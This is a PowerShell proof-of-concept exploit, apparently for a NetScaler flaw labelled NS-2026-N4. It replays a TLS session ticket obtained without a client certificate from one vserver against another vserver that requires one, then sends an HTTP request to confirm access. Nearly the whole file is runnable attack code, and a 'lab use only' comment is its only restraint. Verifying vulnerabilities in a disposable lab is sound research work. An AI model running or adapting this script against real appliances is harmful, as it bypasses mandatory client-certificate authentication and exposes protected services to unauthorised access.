#!/usr/bin/env pwsh
<#
.SYNOPSIS
    NS-2026-N4: demonstrate TLS session-ticket resumption from a lenient
    vserver to a vserver with Client Cert Required: Mandatory.

.DESCRIPTION
    The two vservers must share the same session-ticket key data. The script
    deliberately supplies no client certificate on either connection.

    Lab use only. The target must be a disposable NetScaler lab.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)] [string] $LenientHost,
    [Parameter(Mandatory = $true)] [string] $MandatoryHost,
    [int] $Port = 443,
    [string] $Path = "/",
    [string] $OpenSSL = "C:\Program Files\Git\usr\bin\openssl.exe"
)

$ErrorActionPreference = "Continue"

if (-not (Test-Path $OpenSSL)) {
    throw "OpenSSL not found at $OpenSSL; pass -OpenSSL."
}

$sess = Join-Path $env:TEMP ("n4-ticket-{0}.pem" -f ([guid]::NewGuid().ToString("N")))
try {
    # 1. Obtain a ticket from the lenient vserver. No client certificate.
    $establish = "Q`n" | & $OpenSSL s_client `
        -connect "${LenientHost}:$Port" -tls1_2 -sess_out $sess -quiet 2>&1
    if (-not (Test-Path $sess)) {
        throw "No session file was created. Is sessionTicket enabled on the lenient profile?"
    }

    $sessText = & $OpenSSL sess_id -in $sess -text 2>&1
    if (-not ($sessText -match "TLS session ticket:")) {
        throw "The lenient vserver did not issue a TLS session ticket. Enable sessionTicket and retry."
    }

    # 2. Present the ticket to the mandatory vserver. Still no client certificate.
    $stateOut = "Q`n" | & $OpenSSL s_client `
        -connect "${MandatoryHost}:$Port" -tls1_2 -sess_in $sess -state 2>&1
    $stateText = ($stateOut | Out-String)

    $http = "GET $Path HTTP/1.1`r`nHost: $MandatoryHost`r`nUser-Agent: n4-poc`r`nConnection: close`r`n`r`n"
    $httpOut = $http | & $OpenSSL s_client `
        -connect "${MandatoryHost}:$Port" -tls1_2 -sess_in $sess -quiet 2>&1
    $httpText = ($httpOut | Out-String)

    $reused = $stateText -match "Reused"
    $http200 = $httpText -match "HTTP/1\.[01] 200"

    Write-Host "reused=$reused http200=$http200"
    if (-not $reused) {
        throw "The mandatory vserver did not resume the ticket. The bypass did not reproduce."
    }
    if (-not $http200) {
        Write-Host "Ticket resumed, but the application did not return 200."
        Write-Host "This can still be a TLS-level client-cert bypass; inspect the response below."
    }

    $httpOut | Select-Object -First 80 | ForEach-Object { Write-Host $_ }
}
finally {
    Remove-Item $sess -Force -ErrorAction SilentlyContinue
}
